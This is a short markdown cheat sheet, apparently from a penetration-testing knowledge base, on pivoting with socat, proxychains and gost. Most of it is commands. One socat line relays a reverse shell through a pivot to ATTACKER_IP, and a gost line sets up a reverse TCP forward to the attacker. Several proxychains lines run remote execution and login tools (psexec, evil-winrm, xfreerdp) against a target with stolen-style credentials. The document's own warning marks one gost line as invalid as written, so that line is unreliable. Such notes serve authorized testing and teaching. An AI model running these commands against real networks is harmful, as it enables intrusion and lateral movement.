---
title: socat, proxychains and gost
description: TCP relays with socat, driving a SOCKS proxy with proxychains, and chainable forwarding with gost.
status: needs-review
origin: tunneling/tunneling-pivoting.md §4–5, §11
related:
  - tunneling-and-pivoting/ssh
  - tunneling-and-pivoting/chisel
---

## socat

```bash
# Simple TCP relay on a pivot: pivot:PORT -> TARGET:PORT
socat TCP-LISTEN:PORT,fork,reuseaddr TCP:TARGET_IP:PORT

# Encrypted relay / shell handler
socat OPENSSL-LISTEN:443,cert=cert.pem,verify=0,fork TCP:127.0.0.1:22
# Port forward a reverse shell through a pivot back to attacker
pivot$  socat TCP-LISTEN:4444,fork TCP:ATTACKER_IP:4444
```

## proxychains usage (drives SOCKS from chisel/ssh)

```bash
# /etc/proxychains4.conf  (prefer proxychains4 / proxychains-ng)
#   [ProxyList]
#   socks5 127.0.0.1 1080
proxychains4 -q nmap -sT -Pn -n -p 22,80,445,3389 TARGET_IP
proxychains4 -q impacket-psexec DOMAIN/USER@TARGET_IP
proxychains4 -q evil-winrm -i TARGET_IP -u USER -p PASS
proxychains4 -q xfreerdp /v:TARGET_IP /u:USER /p:PASS
# Notes: SOCKS = TCP only, no ICMP → use -Pn -sT with nmap; full connect scans only.
```

## gost (flexible, cross-platform)

```bash
attacker$ gost -L socks5://:1080                   # local SOCKS
pivot$    gost -L rtcp://:2222/TARGET:22 -F ATTACKER_IP:PORT   # reverse TCP fwd
pivot$    gost -L socks5://:1080 -F forward         # chainable
```

> [!WARNING]
> **Needs review:** `-F` expects a forward node such as `socks5://HOST:PORT`; the word
> `forward` is not one, so this line needs a real upstream proxy address.
> Check the gost documentation for the chain you intend.
